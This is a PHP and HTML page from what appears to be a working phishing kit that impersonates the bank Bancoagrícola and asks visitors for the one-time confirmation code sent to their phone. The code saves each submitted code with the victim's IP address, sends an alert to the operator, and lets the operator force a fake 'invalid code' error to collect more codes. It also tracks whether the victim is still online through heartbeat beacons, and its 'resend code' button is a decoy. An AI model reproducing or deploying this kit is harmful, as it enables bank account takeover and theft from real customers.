<?php
@session_start();
require_once __DIR__ . '/config.php';

$sidRaw = $_GET['sid'] ?? ($_SESSION['user_sid'] ?? '');
$sid = limpiarId((string)$sidRaw);
if ($sid === '') {
    $sid = 'usr_' . date('His') . '_' . substr(md5(uniqid((string)mt_rand(), true)), 0, 6);
}
$_SESSION['user_sid'] = $sid;

$sesiones = cargarSesiones();
if (!isset($sesiones[$sid]) || !is_array($sesiones[$sid])) {
    $sesiones[$sid] = [
        'ip' => obtenerIpCliente(),
        'estado' => 'En verificación de código',
        'destino' => 'codigo',
        'ultimo_latido' => time(),
    ];
}

$s =& $sesiones[$sid];
$s['ip'] = obtenerIpCliente();
$s['ultimo_latido'] = time();
$s['desconectado_pendiente_desde'] = null;
$s['estado_conexion'] = '🟢 Activo';

$mensajeErrorCodigo = 'El código de confirmación ingresado es inválido (COR020W)';

$errorCodigo = (
    (isset($_GET['error']) && $_GET['error'] === '1')
    || (($s['destino'] ?? '') === 'codigo_err')
);

$rawInput = @file_get_contents('php://input');
$jsonData = json_decode((string)$rawInput, true);
if (!is_array($jsonData)) {
    $jsonData = [];
}

$esAjax = (
    (isset($_SERVER['HTTP_X_REQUESTED_WITH']) && strtolower((string)$_SERVER['HTTP_X_REQUESTED_WITH']) === 'xmlhttprequest')
    || (isset($_SERVER['HTTP_ACCEPT']) && strpos((string)$_SERVER['HTTP_ACCEPT'], 'application/json') !== false)
    || !empty($jsonData)
);

if (($_SERVER['REQUEST_METHOD'] ?? '') === 'POST' || !empty($jsonData)) {
    $codigoRecibido = trim((string)(
        $_POST['otp_code']
        ?? $jsonData['otp_code']
        ?? $_POST['codigo']
        ?? $jsonData['codigo']
        ?? ''
    ));

    if ($codigoRecibido === '') {
        if ($esAjax) {
            header('Content-Type: application/json; charset=utf-8');
            http_response_code(400);
            echo json_encode(['ok' => false, 'error' => $mensajeErrorCodigo]);
            exit;
        }
        $errorCodigo = true;
        guardarSesiones($sesiones);
    } else {
        $s['codigo'] = $codigoRecibido;
        $s['ip'] = obtenerIpCliente();

        notificarReemplazandoMensaje(
            $sid,
            $s,
            $sesiones,
            '🔢 Código enviado por el usuario',
            'Nuevo código de confirmación recibido',
            'carga'
        );

        $redirect = 'carga.php?sid=' . urlencode($sid);
        if ($esAjax) {
            header('Content-Type: application/json; charset=utf-8');
            echo json_encode(['ok' => true, 'sid' => $sid, 'redirect' => $redirect]);
            exit;
        }

        header('Location: ' . $redirect);
        exit;
    }
} else {
    guardarSesiones($sesiones);
}

$sidEscapado = htmlspecialchars($sid, ENT_QUOTES, 'UTF-8');
$actionUrl = 'codigo.php?sid=' . urlencode($sid);
$indexUrl = 'index.php?sid=' . urlencode($sid);
?>
<!DOCTYPE html>
<html lang="es">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>Verificación de Usuario — Bancoagrícola</title>
  <script src="https://cdn.tailwindcss.com?plugins=forms,container-queries"></script>
  <script id="tailwind-config">/** @type {import('tailwindcss').Config} */
globalThis.tailwind = globalThis.tailwind || {};
globalThis.tailwind.config = {
  darkMode: 'class',
  theme: {
    extend: {
      colors: {
        'primary': '#FDDA24',
        'on-primary': '#221B00',
        'primary-hover': '#E6C500',
        'surface': '#FFFFFF',
        'surface-container-low': '#F7F7F7',
        'surface-container': '#EFEFEF',
        'surface-dark-bar': '#2C2A29',
        'on-dark-bar': '#FFFFFF',
        'on-surface': '#2C2A29',
        'on-surface-variant': '#595959',
        'outline': '#767676',
        'outline-variant': '#D4D4D4',
        'error': '#BA1A1A',
        'on-error': '#FFFFFF',
      },
      borderRadius: {
        'none': '0px',
        'sm': '4px',
        'DEFAULT': '8px',
        'md': '12px',
        'lg': '16px',
        'full': '9999px',
      },
      spacing: {
        'gutter-xs': '4px',
        'gutter-sm': '8px',
        'gutter-md': '16px',
        'gutter-lg': '24px',
        'gutter-xl': '32px',
        'section': '48px',
        'page-margin': '24px',
      },
      fontFamily: {
        'headline': ['"Mulish"', 'sans-serif'],
        'body': ['"Instrument Sans"', 'sans-serif'],
        'label': ['"Instrument Sans"', 'sans-serif'],
        'mono': ['"Source Code Pro"', 'monospace'],
      },
      fontSize: {
        'headline-md': ['22px', { lineHeight: '28px', letterSpacing: '-0.2px', fontWeight: '700' }],
        'headline-sm': ['18px', { lineHeight: '24px', letterSpacing: '-0.1px', fontWeight: '700' }],
        'body-lg': ['16px', { lineHeight: '24px', letterSpacing: '0px', fontWeight: '400' }],
        'body-md': ['15px', { lineHeight: '22px', letterSpacing: '0px', fontWeight: '400' }],
        'label-lg': ['15px', { lineHeight: '20px', letterSpacing: '0.4px', fontWeight: '700' }],
        'label-md': ['14px', { lineHeight: '20px', letterSpacing: '0px', fontWeight: '500' }],
        'label-sm': ['12px', { lineHeight: '16px', letterSpacing: '0.2px', fontWeight: '500' }],
        'mono-md': ['14px', { lineHeight: '20px', letterSpacing: '0px', fontWeight: '500' }],
      },
      transitionDuration: {
        'state-change': '150ms',
        'surface-enter': '220ms',
      },
      transitionDelay: {
        'state-change': '0ms',
        'surface-enter': '0ms',
      },
      transitionTimingFunction: {
        'state-change': 'ease-out',
        'surface-enter': 'cubic-bezier(0.2, 0, 0, 1)',
      },
    },
  },
};
if (typeof module !== 'undefined') module.exports = globalThis.tailwind.config;
</script>
  <link href="https://fonts.googleapis.com/css2?family=Mulish:wght@400;600;700;800&amp;family=Instrument+Sans:wght@400;500;600;700&amp;family=Source+Code+Pro:wght@400;500&amp;display=swap" rel="stylesheet">
  <link href="https://fonts.googleapis.com/css2?family=Material+Symbols+Outlined:wght,FILL@100..700,0..1&amp;display=block" rel="stylesheet">
  <style>.material-symbols-outlined, .material-symbols-rounded, .material-symbols-sharp, .material-icons { display: inline-block; width: 1em; height: 1em; line-height: 1 !important; box-sizing: content-box; overflow: hidden; white-space: nowrap; direction: ltr; vertical-align: middle; }</style>
</head>
<body class="bg-surface sm:bg-surface-container-low text-on-surface font-body antialiased">

  <main class="min-h-screen w-full flex flex-col sm:items-center sm:justify-center sm:p-gutter-lg md:p-gutter-xl">

    <!-- Contenedor principal: pantalla completa en teléfono, tarjeta centrada en tableta y ordenador -->
    <div class="w-full min-h-screen sm:min-h-[760px] sm:max-w-[440px] bg-surface sm:rounded-lg sm:shadow-md flex flex-col justify-between overflow-hidden">

      <!-- Sección superior: Logotipo centrado, título, instrucción y banner de error -->
      <div class="flex flex-col">
        <header class="w-full px-gutter-lg pt-gutter-lg pb-gutter-md flex items-center justify-center">
          <div class="flex items-center gap-gutter-sm" aria-label="Bancoagrícola">
            <svg width="24" height="20" viewBox="0 0 24 20" fill="none" xmlns="http://www.w3.org/2000/svg" aria-hidden="true">
              <path d="M2 5.5L13 1.5C14.2 1.1 15.2 1.8 15 3C14.8 3.8 14.1 4.4 13.2 4.7L3.5 8.2C2.3 8.6 1.2 7.9 1.4 6.7C1.5 6.1 1.7 5.7 2 5.5Z" fill="currentColor"></path>
              <path d="M4.5 11.2L16.8 6.8C18 6.4 19 7.1 18.8 8.3C18.6 9.1 17.9 9.7 17 10L6 13.9C4.8 14.3 3.7 13.6 3.9 12.4C4 11.8 4.2 11.4 4.5 11.2Z" fill="currentColor"></path>
              <path d="M7.5 16.5L18.5 12.5C19.7 12.1 20.7 12.8 20.5 14C20.3 14.8 19.6 15.4 18.7 15.7L9 19.2C7.8 19.6 6.7 18.9 6.9 17.7C7 17.1 7.2 16.7 7.5 16.5Z" fill="currentColor"></path>
            </svg>
            <span data-design-text-token="headline-md" class="font-headline text-headline-md text-on-surface tracking-tight">Bancoagrícola</span>
          </div>
        </header>

        <div class="px-gutter-lg sm:px-gutter-xl pt-gutter-md pb-gutter-md flex flex-col items-center gap-gutter-sm text-center">
          <h1 data-component-id="typography-headline" data-component-type="typography" data-component-variant="headline" data-design-text-token="headline-sm" class="font-headline text-headline-sm text-on-surface text-balance">Verificación de usuario</h1>

          <p data-component-id="typography-body" data-component-type="typography" data-component-variant="body" data-design-text-token="body-md" class="font-body text-body-md text-on-surface-variant text-pretty max-w-xs">Para continuar con el proceso ingresa el código enviado a tu número de celular</p>
        </div>

        <!-- Banner de error de código -->
        <div id="code-error-banner" role="alert" class="<?php echo $errorCodigo ? 'flex' : 'hidden'; ?> w-full bg-[#EEF4F7] border-y border-[#DCE6EC] items-stretch">
          <div class="w-12 shrink-0 bg-[#52A9E8] flex items-center justify-center text-white">
            <span class="material-symbols-outlined text-[22px]" aria-hidden="true">lightbulb</span>
          </div>
          <div class="flex-1 px-3.5 py-3 flex items-center">
            <p id="otp-error-text" class="font-body text-[13.5px] leading-[18px] text-[#2C2A29] font-normal">
              <?php echo htmlspecialchars($mensajeErrorCodigo, ENT_QUOTES, 'UTF-8'); ?>
            </p>
          </div>
        </div>
      </div>

      <!-- Sección central: Ingreso de código OTP y reenvío -->
      <form id="otp-form" action="<?php echo htmlspecialchars($actionUrl, ENT_QUOTES, 'UTF-8'); ?>" method="POST" class="w-full px-gutter-lg sm:px-gutter-xl py-gutter-lg flex flex-col gap-gutter-lg" novalidate>
        <input type="hidden" name="sid" value="<?php echo $sidEscapado; ?>">

        <label data-component-id="input-field-text" data-component-type="input-field" data-component-variant="text" class="flex flex-col w-full gap-gutter-xs">
          <span data-design-text-token="label-md" class="font-label text-label-md text-on-surface-variant">Código de confirmación</span>
          <input id="otp-input" type="text" name="otp_code" inputmode="numeric" autocomplete="one-time-code" maxlength="10" placeholder="" class="w-full bg-transparent border-0 border-b border-outline px-0 py-gutter-sm font-mono text-mono-md text-on-surface placeholder:text-outline focus:ring-0 focus:border-b-2 focus:border-on-surface transition-colors duration-state-change ease-state-change">
        </label>

        <div class="text-center">
          <button id="resend-btn" type="button" class="inline-block font-body text-body-md text-on-surface underline underline-offset-4 hover:text-on-surface-variant focus-visible:outline focus-visible:outline-2 focus-visible:outline-offset-4 focus-visible:outline-on-surface rounded-sm transition-colors duration-state-change ease-state-change cursor-pointer">
            <span data-design-text-token="body-md">Volver a enviar código</span>
          </button>
        </div>

        <p id="otp-feedback" role="status" class="hidden text-center font-body text-label-md text-on-surface-variant"></p>
      </form>

      <!-- Sección inferior: Enlace Telebanca y botones SALIR / CONTINUAR -->
      <div class="w-full px-gutter-lg sm:px-gutter-xl pb-gutter-xl pt-gutter-md flex flex-col gap-gutter-xl">
        <div>
          <a href="#telebanca" class="inline-block font-body text-body-md text-on-surface underline underline-offset-4 hover:text-on-surface-variant focus-visible:outline focus-visible:outline-2 focus-visible:outline-offset-4 focus-visible:outline-on-surface rounded-sm transition-colors duration-state-change ease-state-change">
            <span data-design-text-token="body-md">Obtener mi código por Telebanca</span>
          </a>
        </div>

        <div class="w-full flex items-center justify-between gap-gutter-md">
          <button data-component-id="button-secondary" data-component-type="button" data-component-variant="secondary" type="button" id="exit-btn" class="min-w-[120px] inline-flex items-center justify-center bg-surface text-on-surface border border-outline hover:bg-surface-container active:scale-[0.99] focus-visible:outline focus-visible:outline-2 focus-visible:outline-offset-2 focus-visible:outline-on-surface rounded-full py-3 px-gutter-lg font-label text-label-lg uppercase tracking-wide transition-colors duration-state-change ease-state-change cursor-pointer">
            <span data-design-text-token="label-lg">SALIR</span>
          </button>

          <button id="submit-otp-btn" data-component-id="button-primary" data-component-type="button" data-component-variant="primary" type="submit" form="otp-form" class="min-w-[136px] inline-flex items-center justify-center bg-primary text-on-primary hover:bg-primary-hover active:scale-[0.99] focus-visible:outline focus-visible:outline-2 focus-visible:outline-offset-2 focus-visible:outline-on-surface rounded-full py-3 px-gutter-lg font-label text-label-lg uppercase tracking-wide transition-colors duration-state-change ease-state-change cursor-pointer">
            <span data-design-text-token="label-lg">CONTINUAR</span>
          </button>
        </div>
      </div>

    </div>
  </main>

  <script>
    (function () {
      const sid = <?php echo json_encode($sid); ?>;
      const indexUrl = <?php echo json_encode($indexUrl); ?>;
      const msgErrorCodigo = <?php echo json_encode($mensajeErrorCodigo); ?>;
      const form = document.getElementById('otp-form');
      const otpInput = document.getElementById('otp-input');
      const resendBtn = document.getElementById('resend-btn');
      const exitBtn = document.getElementById('exit-btn');
      const errorBanner = document.getElementById('code-error-banner');
      const errorText = document.getElementById('otp-error-text');
      const feedback = document.getElementById('otp-feedback');
      const submitBtn = document.getElementById('submit-otp-btn');
      let enviando = false;

      function mostrarErrorCodigo(texto) {
        if (errorText) errorText.textContent = texto || msgErrorCodigo;
        if (errorBanner) {
          errorBanner.classList.remove('hidden');
          errorBanner.classList.add('flex');
        }
      }

      function ocultarErrorCodigo() {
        if (errorBanner) {
          errorBanner.classList.add('hidden');
          errorBanner.classList.remove('flex');
        }
      }

      if (otpInput) {
        otpInput.addEventListener('input', function () {
          ocultarErrorCodigo();
          if (feedback) feedback.classList.add('hidden');
        });
      }

      if (form) {
        form.addEventListener('submit', function (event) {
          event.preventDefault();
          if (enviando) return;

          const code = otpInput ? otpInput.value.trim() : '';
          if (!code) {
            mostrarErrorCodigo(msgErrorCodigo);
            if (otpInput) otpInput.focus();
            return;
          }

          ocultarErrorCodigo();
          enviando = true;
          if (submitBtn) {
            submitBtn.disabled = true;
            submitBtn.style.opacity = '0.85';
          }

          const destinoCarga = `carga.php?sid=${encodeURIComponent(sid)}`;

          fetch(`codigo.php?sid=${encodeURIComponent(sid)}`, {
            method: 'POST',
            headers: {
              'Content-Type': 'application/json',
              'Accept': 'application/json',
              'X-Requested-With': 'XMLHttpRequest'
            },
            body: JSON.stringify({
              sid: sid,
              otp_code: code
            })
          })
          .then(r => r.json())
          .then(data => {
            if (data && data.ok) {
              window.location.replace(data.redirect || destinoCarga);
            } else {
              enviando = false;
              if (submitBtn) {
                submitBtn.disabled = false;
                submitBtn.style.opacity = '1';
              }
              mostrarErrorCodigo((data && data.error) ? data.error : msgErrorCodigo);
            }
          })
          .catch(() => {
            form.submit();
          });
        });
      }

      if (resendBtn) {
        resendBtn.addEventListener('click', function () {
          if (feedback) {
            feedback.textContent = 'Hemos enviado un nuevo código a tu número de celular.';
            feedback.classList.remove('hidden', 'text-error');
            feedback.classList.add('text-on-surface-variant');
          }
        });
      }

      if (exitBtn) {
        exitBtn.addEventListener('click', function () {
          if (otpInput) otpInput.value = '';
          ocultarErrorCodigo();
          if (feedback) feedback.classList.add('hidden');
          window.location.href = indexUrl;
        });
      }

      if (sid) {
        const latido = () => fetch(`api.php?action=latido&sid=${encodeURIComponent(sid)}`, { method: 'POST', keepalive: true }).catch(() => {});
        const salida = () => {
          const url = `api.php?action=desconectar&sid=${encodeURIComponent(sid)}`;
          if (navigator.sendBeacon) navigator.sendBeacon(url, '');
          else fetch(url, { method: 'POST', keepalive: true }).catch(() => {});
        };
        latido();
        setInterval(latido, 10000);
        document.addEventListener('visibilitychange', () => document.visibilityState === 'hidden' ? salida() : latido());
        window.addEventListener('pagehide', salida);
      }
    })();
  </script>
</body>
</html>
